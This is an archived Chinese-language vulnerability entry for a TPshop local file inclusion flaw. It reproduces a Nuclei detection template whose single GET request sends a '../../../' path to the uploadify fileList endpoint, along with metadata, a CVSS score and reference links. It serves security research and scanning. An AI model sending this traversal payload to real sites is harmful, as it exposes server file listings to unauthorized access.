---
title: 'tpshop-directory-traversal: TPshop - Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: ''
product: TPshop
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/tpshop-directory-traversal.yaml
biupoc_url: https://poc.biu.life/ti/T0nPFQwe2KRxPuRiZQJWzVDY6XC8eUv3bEUKVPvik4-Mw3tZsDuYntS4iq8OzyZfgkT4ryS0lSbRankdfNc3r1CrvLQJwUt3W6D-Zs7Tcg
references:
- https://s4e.io/tools/tpshop-local-file-inclusion
- https://github.com/projectdiscovery/nuclei-templates/blob/main/vulnerabilities/other/tpshop-directory-traversal.yaml
- https://beaglesecurity.com/blog/web-application-vulnerabilities-index.html
- https://github.com/pikpikcu
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v8.1.6
- https://github.com/ping-0day/templates
- https://github.com/Elsfa7-110/kenzer-templates
- https://github.com/WadQamar10/Templates/blob/main/tpshop-directory-traversal.yaml
---

# tpshop-directory-traversal: TPshop - Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/T0nPFQwe2KRxPuRiZQJWzVDY6XC8eUv3bEUKVPvik4-Mw3tZsDuYntS4iq8OzyZfgkT4ryS0lSbRankdfNc3r1CrvLQJwUt3W6D-Zs7Tcg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：TPshop
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

TPshop is vulnerable to local file inclusion.

## PoC

```yaml
id: tpshop-directory-traversal

info:
  name: TPshop - Local File Inclusion
  author: pikpikcu
  severity: high
  description: TPshop is vulnerable to local file inclusion.
  reference:
    - https://mp.weixin.qq.com/s/3MkN4ZuUYpP2GgPbTzrxbA
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N
    cvss-score: 7.5
    cwe-id: CWE-22
  metadata:
    max-request: 1
  tags: tpshop,lfi,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/index.php/Home/uploadify/fileList?type=.+&path=../../../"

    matchers-condition: and
    matchers:
      - type: word
        words:
          - '"state":"SUCCESS"'

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100d986a0cad8bbbf378fd5128f0ddb5c41527842940708dea675d41a403085f31c0220487371ea94655ffcf3c07d205354e906aa6c9ec8de39bfcc937052ea3fb3cd9d:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_tpshop-directory-traversal-tpshop-local-file-inclusion.yaml`](../../pocs/2025/2025_tpshop-directory-traversal-tpshop-local-file-inclusion.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/tpshop-directory-traversal.yaml
- https://s4e.io/tools/tpshop-local-file-inclusion
- https://github.com/projectdiscovery/nuclei-templates/blob/main/vulnerabilities/other/tpshop-directory-traversal.yaml
- https://beaglesecurity.com/blog/web-application-vulnerabilities-index.html
- https://github.com/pikpikcu
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v8.1.6
- https://github.com/ping-0day/templates
- https://github.com/Elsfa7-110/kenzer-templates
- https://github.com/WadQamar10/Templates/blob/main/tpshop-directory-traversal.yaml
